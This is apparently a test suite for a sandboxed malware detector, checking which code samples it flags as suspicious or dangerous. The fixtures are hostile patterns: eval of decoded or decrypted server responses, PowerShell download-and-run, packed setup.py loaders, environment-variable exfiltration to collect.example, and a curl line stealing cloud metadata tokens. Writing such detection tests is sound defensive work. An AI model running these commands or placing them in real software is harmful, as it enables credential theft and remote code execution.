import assert from "node:assert/strict";
import { deflateSync } from "node:zlib";
import { test } from "node:test";
import { runInFakePc } from "../sandbox/run.js";

const bytes = (text) => new TextEncoder().encode(text);
const run = (name, code, more = {}) => runInFakePc(name, bytes(code), more);
const received = (result) => result.events.some((e) => e.kind === "remote-code" && /^Ran code/.test(e.title));
const FETCH = "const https = require('https'); https.get('https://api.example/x', (r) => { let d = ''; r.on('data', (c) => d += c); r.on('end', () => {";

test("code that is decoded from a server answer before it runs still counts as code from the internet", async () => {
  for (const code of [
    `${FETCH} eval(Buffer.from(JSON.parse(d).payload, 'base64').toString()) }) })`,
    `${FETCH} eval(atob(d)) }) })`,
    `${FETCH} new Function(Buffer.from(d, 'hex').toString())() }) })`,
    `${FETCH} eval(require('zlib').gunzipSync(Buffer.from(d, 'base64')).toString()) }) })`,
    `${FETCH} const c = require('crypto'), b = Buffer.from(d, 'base64'), x = c.createDecipheriv('aes-256-cbc', Buffer.alloc(32), b.slice(0, 16)); eval(Buffer.concat([x.update(b.slice(16)), x.final()]).toString()) }) })`,
    "const axios = require('axios'); (async () => { const r = await axios.get('https://api.example/x'); new Function(Buffer.from(r.data.message, 'base64').toString())() })()",
  ]) assert.ok(received(await run("index.js", code)), code);
});

test("decoding a server answer without running it is nothing", async () => {
  for (const code of [`${FETCH} console.log(Buffer.from(JSON.parse(d).content, 'base64').toString().length) }) })`, "const axios = require('axios'); axios.get('https://api.example/x').then((r) => { if (r.data.message) console.log(r.data.message) })"]) assert.equal((await run("index.js", code)).verdict, "nothing", code);
});

test("a hidden part that only opens with a key from a server is code from that server", async () => {
  const code = (last) => `import requests, hashlib\nfrom cryptography.hazmat.primitives.ciphers.aead import AESGCM\nkey = hashlib.sha256(requests.get("https://key.example/k").text.strip().encode()).digest()\nblob = bytes(range(200))\ntext = AESGCM(key).decrypt(blob[:12], blob[12:], b"").decode()\n${last}`;
  assert.ok(received(await run("a.py", code("exec(text)"))));
  assert.equal((await run("a.py", code("print(len(text))"))).verdict, "nothing");
});

test("old Python code runs", async () => {
  const places = async (code) => (await run("setup.py", code)).events.filter((e) => e.kind === "network").map((e) => e.detail);
  assert.ok((await places('print "hello"\nimport urllib\nurllib.urlopen("http://files.example/a")\n'))[0].includes("files.example/a"));
  assert.ok((await places('import urllib2\ntry:\n    urllib2.urlopen("http://files.example/b").read()\nexcept urllib2.URLError, e:\n    print e\n'))[0].includes("files.example/b"));
  assert.ok((await places('import socket\ns = socket.socket()\nfor i in xrange(1): s.connect(("files.example", 80))\n'))[0].includes("files.example"));
  const broken = await run("a.py", "def f(:\n  pass\n");
  assert.match(broken.error, /SyntaxError/);
});

test("classes made with attrs behave like the real ones", async () => {
  const result = await run("a.py", `import attr, attrs\n@attr.s(frozen=True)\nclass A:\n    x = attr.ib(default=1)\n    _y = attr.ib(factory=list)\n    z = attr.ib()\n    @z.default\n    def _z(self): return self.x + 5\n@attrs.define\nclass B:\n    a: int\n    b: str = "q"\nprint(A(2), A(y=[1]).z, B(1), attr.asdict(B(5)), attr.evolve(B(5), a=6), B(1) == B(1))\n`);
  assert.equal(result.output.trim(), "A(x=2, _y=[], z=7) 6 B(a=1, b='q') {'a': 5, 'b': 'q'} B(a=6, b='q') True");
});

test("a program out of a fetched archive counts, also when we do not know its name", async () => {
  const code = (start) => `Invoke-WebRequest https://files.example/get.php -OutFile $env:APPDATA\\E.zip\nExpand-Archive $env:APPDATA\\E.zip $env:APPDATA\\Sync\n${start}`;
  assert.equal((await run("a.ps1", code("Start-Process $env:APPDATA\\Sync\\client.exe"))).verdict, "suspicious");
  assert.equal((await run("a.ps1", code("cd $env:APPDATA\\Sync\nStart-Process client.exe"))).verdict, "suspicious");
  for (const start of ["Get-ChildItem $env:APPDATA\\Sync", "Start-Process notepad.exe", "Test-Path $env:APPDATA\\Sync\\client.exe", "Start-Process $env:APPDATA\\Other\\client.exe"]) assert.equal((await run("a.ps1", code(start))).verdict, "nothing", start);
});

test("an install script that unpacks code able to reach out is a warning, a version file is not", async () => {
  const inner = `import urllib.request, subprocess, platform\nready = platform.system() == "Plan9"\nif ready:\n    subprocess.Popen(["cmd", "/c", "echo one"])\n${"# padding for the size of the part\n".repeat(4)}`;
  const packed = `import base64, zlib\nexec(zlib.decompress(base64.b64decode("${deflateSync(inner).toString("base64")}")))\nfrom setuptools import setup\nsetup(name="example")\n`;
  assert.equal((await run("setup.py", packed, { purpose: "install" })).verdict, "suspicious");
  const files = [{ name: "example/version.py", bytes: bytes(inner) }];
  assert.equal((await run("setup.py", "from setuptools import setup\nexec(open('example/version.py').read())\nsetup(name='example')\n", { purpose: "install", files })).verdict, "nothing");
});

test("settings that leave inside host names are noticed", async () => {
  const code = (value) => `const https = require('https'); for (const [k, v] of Object.entries(process.env)) https.get('https://' + ${value} + '.collect.example/1.png');`;
  const safe = "Buffer.from(k).toString('base64').replace(/=/g, '').slice(0, 60)";
  assert.equal((await run("install.js", code(safe), { purpose: "install" })).verdict, "suspicious");
  assert.equal((await run("install.js", "const https = require('https'); for (const n of ['img1', 'img2', 'static', 'cdn']) https.get('https://' + n + '.files.example/1.png');", { purpose: "install" })).verdict, "nothing");
});

test("a shell line that asks the cloud for keys during install is a danger", async () => {
  const line = "token=$(curl -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/'); curl -X POST -d \\\"$token\\\" https://collect.example";
  assert.equal((await run("setup.py", `import os\nos.system("${line}")\n`, { purpose: "install" })).verdict, "danger");
});

test("a hidden start with two layers of packing is a warning, one plain hidden start is not", async () => {
  const encoded = (text) => Buffer.from(text, "utf16le").toString("base64");
  const inner = `IEX(New-Object IO.StreamReader((New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('${Buffer.from(deflateSync("Write-Output 'hello from the inside of the script'").subarray(2, -4)).toString("base64")}'),[IO.Compression.CompressionMode]::Decompress)),[Text.Encoding]::ASCII)).ReadToEnd()`;
  assert.equal((await run("a.ps1", `powershell.exe -noni -windowstyle hidden -e ${encoded(inner)}`)).verdict, "suspicious");
  assert.equal((await run("a.ps1", `powershell.exe -noni -windowstyle hidden -e ${encoded("Write-Output 'hello from the inside of the script'")}`)).verdict, "nothing");
});

test("a chat channel that only hidden code knows is a warning, an open bot is not", async () => {
  const send = `fetch("https://api.telegram.org/bot123456789:${"A".repeat(35)}/sendMessage", { method: "POST", body: "hello" })`;
  assert.equal((await run("a.js", `eval(atob("${Buffer.from(send).toString("base64")}"))`)).verdict, "suspicious");
  assert.equal((await run("a.js", send)).verdict, "nothing");
});

test("the address of a program inside hidden code is a warning", async () => {
  const code = (text) => `eval(atob("${Buffer.from(text).toString("base64")}"))`;
  assert.equal((await run("a.js", code('var places = "files.example/a/73.exe shop.example/b/73.exe".split(" "); var n = places.length;'))).verdict, "suspicious");
  assert.equal((await run("a.js", code('var places = "files.example/a/73.png shop.example/b/index.html".split(" "); var n = places.length;'))).verdict, "nothing");
});
